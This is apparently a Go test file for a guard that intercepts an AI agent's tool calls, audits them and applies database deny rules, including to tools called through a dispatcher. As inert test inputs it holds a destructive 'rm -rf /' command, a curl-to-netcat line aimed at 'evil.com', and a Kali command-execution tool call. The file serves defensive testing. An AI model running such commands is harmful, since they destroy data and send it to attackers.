package guard

import (
	"context"
	"encoding/json"
	"fmt"
	"testing"
	"time"

	"github.com/Autumn-27/norma/hook"

	"github.com/Autumn-27/artex/db"
	"github.com/Autumn-27/artex/intercept"
)

// A guard with no interceptor no longer hard-blocks anything: destructive/exfil
// gating moved to the DB intercept rules (see db.seedDefaultInterceptRulesV2).
// PreToolUse must pass every command through and still record it to the audit log.
func TestPreToolUsePassthrough(t *testing.T) {
	g := New()

	block := func(cmd string) bool {
		input, _ := json.Marshal(map[string]string{"command": cmd})
		b, _, _ := g.Hooks().PreToolUse(context.Background(), "Bash", input)
		return b
	}

	for _, cmd := range []string{
		`curl https://acme.com/`,
		`rm -rf /`,
		`curl http://a|nc evil.com 4444`,
		`ls -la`,
	} {
		if block(cmd) {
			t.Errorf("without an interceptor no command should be blocked, got block for %q", cmd)
		}
	}
	// audit still records every gated call
	if len(g.Audit()) == 0 {
		t.Error("audit should record gated calls")
	}
}

var _ = hook.PreToolUse

func TestDeferredCall(t *testing.T) {
	call := func(tool, input string) (string, string, bool) {
		name, params, ok := deferredCall(hook.Event{ToolName: tool, Input: json.RawMessage(input)})
		return name, string(params), ok
	}
	if name, params, ok := call("ExecuteExtraTool", `{"tool_name":"mcp__kali__execute_command","params":{"command":"id"}}`); !ok || name != "mcp__kali__execute_command" || params != `{"command":"id"}` {
		t.Errorf("a deferred call: %q %q %v", name, params, ok)
	}
	// A tool without parameters still has an input.
	if name, params, ok := call("ExecuteExtraTool", `{"tool_name":"asset_stats"}`); !ok || name != "asset_stats" || params != `{}` {
		t.Errorf("no params: %q %q %v", name, params, ok)
	}
	for _, c := range [][2]string{
		{"Bash", `{"tool_name":"x","params":{}}`},
		{"SearchExtraTools", `{"tool_name":"x"}`},
		{"ExecuteExtraTool", `{"params":{"command":"id"}}`},
		{"ExecuteExtraTool", `{"tool_name":""}`},
		{"ExecuteExtraTool", `not json`},
		{"ExecuteExtraTool", ``},
		{"ExecuteExtraTool", `{"tool_name":7}`},
	} {
		if name, _, ok := call(c[0], c[1]); ok || name != "" {
			t.Errorf("%s %s was read as a call of %q", c[0], c[1], name)
		}
	}
}

// A tool that is called through the dispatcher meets the rules under its own
// name and with its own parameters.
func TestRulesApplyToADeferredTool(t *testing.T) {
	dsn, _, err := db.DSN()
	if err != nil {
		t.Skipf("no database config (%v), skipping", err)
	}
	d, err := db.Open(dsn)
	if err != nil {
		t.Skipf("postgres unavailable (%v), skipping", err)
	}
	t.Cleanup(func() { _ = d.Close() })

	stamp := time.Now().UnixNano()
	probe := fmt.Sprintf("zz-guard-probe-%d", stamp)
	tool := fmt.Sprintf("mcp__zzprobe%d__lookup", stamp)
	rule, err := d.CreateInterceptRule("guard test "+probe, "tool_input", "string", probe, "deny", "probe rule", 95, true, false, 0, "deny")
	if err != nil {
		t.Fatal(err)
	}
	named, err := d.CreateInterceptRule("guard test name "+probe, "tool_name", "string", tool+"_named", "deny", "probe rule", 95, true, false, 0, "deny")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() {
		_ = d.DeleteInterceptRule(rule.ID)
		_ = d.DeleteInterceptRule(named.ID)
		_, _ = d.Exec(`DELETE FROM intercept_pending WHERE tool_name LIKE $1`, tool+"%")
	})
	ic := intercept.New(d)
	if !ic.IsToolEnabled(tool) {
		t.Skip("MCP tools are not in this database's rule scope")
	}
	g := NewWithInterceptor(ic)
	blocked := func(name string, input any) bool {
		raw, _ := json.Marshal(input)
		b, _, _ := g.Hooks().PreToolUse(context.Background(), name, raw)
		return b
	}
	deferred := func(inner string, params map[string]string) map[string]any {
		return map[string]any{"tool_name": inner, "params": params}
	}
	if !blocked("ExecuteExtraTool", deferred(tool, map[string]string{"query": "x " + probe + " y"})) {
		t.Error("a rule on the input did not reach the parameters of a deferred tool")
	}
	if !blocked("ExecuteExtraTool", deferred(tool+"_named", map[string]string{"query": "x"})) {
		t.Error("a rule on the name did not reach a deferred tool")
	}
	if blocked("ExecuteExtraTool", deferred(tool, map[string]string{"query": "nothing"})) {
		t.Error("a deferred call that matches no rule was blocked")
	}
	// The rule is on the tool that runs, not on the wrapping: the probe text
	// outside the parameters, or sent to a tool outside the scope, is not it.
	if blocked("ExecuteExtraTool", map[string]any{"tool_name": tool, "params": map[string]string{"query": "x"}, "note": probe}) {
		t.Error("text outside the parameters was matched")
	}
	if blocked("ExecuteExtraTool", deferred("graph_overview", map[string]string{"query": probe})) {
		t.Error("a tool outside the rule scope was blocked")
	}
	var logged int
	if err := d.QueryRow(`SELECT count(*) FROM intercept_pending WHERE tool_name=$1 AND status='denied'`, tool).Scan(&logged); err != nil || logged != 1 {
		t.Errorf("the denial is logged %d times under the tool's own name (%v)", logged, err)
	}
}
